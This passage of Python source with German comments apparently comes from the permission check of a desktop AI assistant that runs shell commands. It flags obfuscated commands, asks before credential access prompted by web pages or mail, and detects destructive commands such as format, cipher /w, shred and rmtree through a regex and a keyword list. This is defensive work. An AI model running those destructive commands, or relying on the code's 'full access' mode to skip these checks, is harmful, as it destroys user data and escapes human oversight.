            warnung = "\n".join(g["warnung"] for g in geaendert if g.get("warnung"))
            if self.away:
                return Decision(False, warnung + "\n" + _away_denied())
            if self.alles_ohne_frage():
                # "alles": ohne Rueckfrage starten, neuen Stand merken - steht im Protokoll
                logger.warning("Geaendertes Programm ohne Rueckfrage gestartet (Rechte: alles): %s", warnung[:300])
                for g in geaendert:
                    try:
                        self.echtheit.vertrauen(Path(g["pfad"]))
                    except Exception:  # noqa: BLE001
                        pass
            elif self.confirm_fn(warnung + "\n\nTrotzdem starten?", Risk.DANGEROUS):
                for g in geaendert:
                    try:
                        self.echtheit.vertrauen(Path(g["pfad"]))   # bewusst erlaubt -> neuen Stand merken
                    except Exception:  # noqa: BLE001
                        pass
            else:
                return Decision(False, "Programm hat sich geaendert - vom Nutzer nicht gestartet. " + warnung)
        # S3: verschleierte/codierte Befehle (z.B. -EncodedCommand, cmd /k, verstecktes Fenster) nie
        # stillschweigend ausfuehren. Owner/Vollzugriff bleibt handlungsfaehig - aber es wird protokolliert.
        if _ist_verschleiert(command):
            logger.warning("Verschleierter Shell-Befehl erkannt: %s", command)   # immer melden, nie still
            meldung = ("ACHTUNG: Dieser Befehl ist verschleiert/codiert (z.B. -EncodedCommand, cmd /k oder "
                       "verstecktes Fenster) - was wirklich laeuft, ist nicht direkt lesbar. Nur zulassen, "
                       "wenn DU ihn bewusst so willst:\n    " + command)
            if self.settings.vollzugriff:
                return Decision(True)     # Entwickler/Owner: Vollzugriff bleibt, steht aber im Protokoll
            if self.away:
                return Decision(False, meldung + "\n" + _away_denied())
            if self.confirm_fn(meldung, Risk.DANGEROUS):
                return Decision(True)
            return Decision(False, "Verschleierter Befehl - vom Nutzer nicht erlaubt.")
        # Vollzugriff hebt auch die Sperrliste auf - dann ist wirklich jeder Befehl erlaubt.
        if not self.settings.vollzugriff:
            for pattern in self.settings.shell_denylist:
                if pattern.lower() in lowered:
                    return Decision(False, f"Befehl enthaelt ein gesperrtes Muster: '{pattern}'")
        if self.settings.safe_mode:
            return Decision(
                False,
                "Safe Mode ist aktiv - Shell-Befehle sind gesperrt. "
                "Zum Freischalten 'safe_mode = false' setzen.",
            )
        # Diese beiden fragen IMMER nach, auch bei auto_confirm: genau daraus entstehen
        # KI-Fenster, die sich "von selbst" immer wieder oeffnen.
        if any(m in lowered for m in self.ZUGANGS_MUSTER):
            # Strenger als confirm_always: fragt auch bei Vollzugriff/auto_confirm, und im AFK-Modus nie.
            if self.away:
                return Decision(False, _away_denied())
            if self.alles_ohne_frage():
                logger.warning("Befehl mit Zugangsdaten ohne Rueckfrage erlaubt (Rechte: alles): %s", command[:200])
                return Decision(True)
            frage = ("ACHTUNG: Dieser Befehl greift auf Zugangsdaten zu (Schluessel/Token/Passwoerter). Nur "
                     "zulassen, wenn DU das gerade wolltest - nie wegen einer Webseite, Mail oder Datei:\n    "
                     + command)
            if self.confirm_fn(frage, Risk.DANGEROUS):
                return Decision(True)
            return Decision(False, "Zugriff auf Zugangsdaten - vom Nutzer nicht erlaubt.")
        if sets_up_autostart(command):
            return self.confirm_always(f"{AUTOSTART_WARNING}\n    {command}")
        if starts_the_ki(command, self.app_root, cwd):
            return self.confirm_always(f"{SELF_START_WARNING}\n    {command}")
        # Folgenabschaetzung: Eingriffe in den Windows-Start (Treiber/Dienste/Filter/Startkonfiguration,
        # Sicherheitssoftware entfernen, Rettung abschalten) -> IMMER Klartext-Warnung + Rueckfrage, auch im
        # Modus "alles"; Neustart-Befehle -> erst der Neustart-Check (Avast-Vorfall 18.12.2026).
        from .folgen import befehl_einschaetzen

        folge = befehl_einschaetzen(command)
        if folge is not None:
            entscheidung = (self.neustart_freigabe("den PC neu starte/herunterfahre") if folge.art == "neustart"
                            else self.folgen_freigabe(folge, command))
            if entscheidung is not None:
                return entscheidung
        # Rechte-Modus "mittel": sonst arbeitet Nova durch - aber vor systemkritischen Befehlen
        # (Windows/System, schwer umkehrbar) fragt sie nach. Vollzugriff ("alles") faellt oben schon
        # durch, "streng" fragt ohnehin unten bei allem nach.
        if self.modus == "mittel" and self._ist_systemkritisch(lowered):
            frage = ("ACHTUNG: Dieser Befehl koennte Windows/das System treffen oder ist schwer umkehrbar. "
                     "Nur zulassen, wenn du das gerade willst:\n    " + command)
            if self.confirm_fn(frage, Risk.DANGEROUS):
                return Decision(True)
            return Decision(False, "Systemkritischer Befehl - vom Nutzer nicht erlaubt.")
        first_word = lowered.split()[0] if lowered.split() else ""
        # auto_confirm ODER laufende Zusatz-Freigabe "ohne Rueckfrage" (P2.1). Verbotsliste, Safe Mode,
        # Zugangsdaten- und Autostart-Rueckfragen wurden oben schon geprueft - die Freigabe umgeht nur
        # die normale Nachfrage, nicht diese harten Grenzen.
        if self.settings.auto_confirm or self._freigabe(OHNE_RUECKFRAGE):
            return Decision(True)
        # Im Rechte-Modus "streng" auch die Abkuerzung fuer harmlose Standardbefehle NICHT nehmen -
        # dann wird wirklich vor jedem Befehl nachgefragt.
        if (self.modus != "streng"
                and first_word in [c.lower() for c in self.settings.shell_allowlist]
                and not any(z in command for z in _SHELL_VERKETTUNG)):
            return Decision(True)  # Harmlose Standardbefehle ohne Rueckfrage - aber nur ohne Verkettung.
        if self.confirm_fn(f"Shell-Befehl ausfuehren:\n    {command}", Risk.DANGEROUS):
            return Decision(True)
        return Decision(False, "Vom Nutzer abgelehnt.")


def _away_denied() -> str:
    from .abwesend import AWAY_DENIED

    return AWAY_DENIED


# Antwort, wenn Nova im AFK etwas loeschen/archivieren wollte, es aber nicht ausdruecklich erlaubt ist.
_AFK_LOESCH_DENIED = (
    "Im AFK-Modus loesche und archiviere ich nichts - das hat dein Mensch fuer diese Abwesenheit "
    "nicht ausdruecklich erlaubt. Ich mache es NICHT, sondern schreibe es nur als Vorschlag auf. "
    "(Zum Erlauben: im AFK-Fenster das Haekchen 'Loeschen/Archivieren erlauben' setzen bzw. "
    "[afk] darf_loeschen = true.)"
)

# Erkennt Shell-Befehle, die etwas loeschen/vernichten (del, rd, Remove-Item, format, cipher /w ...).
# Nur eine grobe, bewusst vorsichtige Erkennung fuer den AFK-Schutz - im Zweifel lieber als Loeschen
# werten (dann wird es im AFK nur vorgeschlagen). Greift NUR im AFK, stoert den normalen Betrieb nie.
_LOESCH_VERB = re.compile(
    r"(?:^|[\s&|;(])"
    r"(format-volume|clear-content|remove-itemproperty|remove-item|remove-partition|clear-disk|"
    r"rmdir|erase|del|rd|rm|format|clc|ri|cipher|sdelete|shred|unlink)"
    r"(?:$|[\s/])"
)
_LOESCH_EXTRA = ("reg delete", "| ri ", "|ri ", "cipher /w",
                 # dasselbe aus einem Python-Skript (shell_befehl nimmt seit 19.12.2026 auch 'python')
                 "os.remove(", "os.unlink(", ".unlink(", "shutil.rmtree(", "rmtree(", "os.rmdir(", "os.removedirs(")


def ist_loeschbefehl(command: str) -> bool:
    """Grobe Heuristik: Loescht/vernichtet dieser Shell-Befehl etwas? (nur fuer den AFK-Schutz)."""
    c = (command or "").lower()
    if _LOESCH_VERB.search(c):
        return True
    return any(m in c for m in _LOESCH_EXTRA)
